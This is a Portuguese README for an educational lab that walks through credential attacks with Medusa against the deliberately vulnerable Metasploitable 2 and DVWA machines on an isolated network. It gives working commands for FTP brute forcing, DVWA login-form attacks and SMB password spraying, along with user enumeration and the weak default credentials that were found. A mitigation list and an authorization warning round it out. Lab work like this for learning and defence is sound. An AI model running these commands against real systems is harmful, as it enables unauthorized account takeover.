# Laboratório de Força Bruta com Medusa e Kali Linux

> ⚠️ **Projeto exclusivamente educacional.** Todos os testes foram planejados para um laboratório isolado com máquinas intencionalmente vulneráveis (Metasploitable 2 e DVWA). Nunca utilize estas técnicas em sistemas sem autorização por escrito. Ataques de força bruta contra sistemas de terceiros são crime.

## Objetivo

Demonstrar, em ambiente controlado, como ataques de força bruta e password spraying funcionam em FTP, aplicações web e SMB, e quais medidas reduzem esse risco.

## Arquitetura do laboratório

```
+-------------------+        Rede Host-Only        +----------------------+
|   Kali Linux      |  ------------------------->  |  Metasploitable 2    |
|   192.168.56.10   |                              |  192.168.56.20       |
|  Medusa / Nmap    |                              |  FTP :21  HTTP :80   |
+-------------------+                              |  SMB :445            |
                                                   +----------------------+
```

- Hypervisor: VirtualBox
- Adaptador 1: NAT (apenas para atualizações)
- Adaptador 2: Host-Only ou Rede Interna (tráfego do laboratório)
- Nenhuma VM exposta à internet

## Preparação

```bash
# No Kali
sudo ip a                      # identificar o IP
ping 192.168.56.20             # testar conectividade
nmap -sV -p21,80,445 192.168.56.20
```

Resultado esperado do Nmap:

| Porta | Serviço | Versão observada |
|---|---|---|
| 21 | FTP | vsftpd 2.3.4 |
| 80 | HTTP | Apache 2.2.8 (DVWA) |
| 445 | SMB | Samba 3.x |

## Cenário 1 — Força bruta em FTP

Wordlists em `wordlists/users.txt` e `wordlists/pass.txt`.

```bash
medusa -h 192.168.56.20 -U wordlists/users.txt -P wordlists/pass.txt -M ftp -t 4 -f
```

Parâmetros:
- `-M ftp`: módulo FTP do Medusa;
- `-t 4`: quatro threads (evita derrubar o serviço);
- `-f`: encerra no primeiro sucesso.

Validação:

```bash
ftp 192.168.56.20
# usuário: msfadmin
# senha: msfadmin
```

**Resultado observado:** credencial padrão `msfadmin:msfadmin` aceita, confirmando o risco de senhas default.

## Cenário 2 — Formulário web do DVWA

Acesse `http://192.168.56.20/dvwa`, faça login e defina **DVWA Security = Low**.

O formulário possui token CSRF, então o Medusa puro falha. Duas abordagens:

### 2.1 Medusa (quando o token não é exigido)

```bash
medusa -h 192.168.56.20 -U wordlists/users.txt -P wordlists/pass.txt -M http \
  -m DIR:/dvwa/login.php \
  -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
  -m FAIL:"Login failed"
```

### 2.2 Script Python com tratamento de CSRF

O script `scripts/dvwa_bruteforce.py` busca o token `user_token`, envia o POST com o cookie de sessão e detecta sucesso pela ausência da mensagem de falha.

```bash
pip install requests
python scripts/dvwa_bruteforce.py --target http://192.168.56.20/dvwa
```

O script recusa alvos que não sejam IPs privados, reforçando o uso apenas em laboratório.

**Resultado observado:** a conta `admin` é descoberta com a senha `password`, mostrando a fragilidade de credenciais previsíveis.

## Cenário 3 — Password spraying em SMB

Enumeração de usuários:

```bash
enum4linux -a 192.168.56.20
# alternativa
nmap --script smb-enum-users -p445 192.168.56.20
```

Spraying com uma senha comum contra a lista de usuários:

```bash
medusa -h 192.168.56.20 -U wordlists/smb_users.txt -p "password" -M smbnt -t 2
```

**Resultado observado:** a conta `msfadmin` aceita a senha `password`, evidenciando o reuso de senhas fracas.

## Resumo dos testes

| Cenário | Serviço | Técnica | Resultado |
|---|---|---|---|
| 1 | FTP (21) | Força bruta com wordlist | Credencial padrão válida |
| 2 | HTTP (80) | Automação de login com CSRF | Credencial fraca válida |
| 3 | SMB (445) | Password spraying | Senha comum aceita |

## Medidas de mitigação

- Política de senha forte e bloqueio temporário após N tentativas.
- MFA em todos os acessos administrativos.
- Desativar FTP e SMBv1; preferir SFTP e SMBv3 com assinatura.
- Rate limiting, CAPTCHA e atraso progressivo em formulários.
- Monitoramento de logs e alerta para múltiplas falhas do mesmo IP.
- Remover credenciais padrão antes de expor qualquer serviço.
- Segmentação de rede e firewall de menor privilégio.

## Estrutura do repositório

```
medusa-bruteforce-lab/
├── README.md
├── wordlists/
│   ├── users.txt
│   ├── pass.txt
│   └── smb_users.txt
├── scripts/
│   └── dvwa_bruteforce.py
└── images/
```

## Aprendizados

O elo mais fraco continua sendo a credencial. Ferramentas como o Medusa apenas automatizam tentativas; a defesa eficaz depende de políticas de autenticação, monitoramento e redução da superfície de exposição.

## Referências

- [Kali Linux](https://www.kali.org/)
- [Medusa](http://www.foofus.net/jmk/medusa/medusa.html)
- [DVWA](https://dvwa.co.uk/)
- [Nmap Book](https://nmap.org/book/)
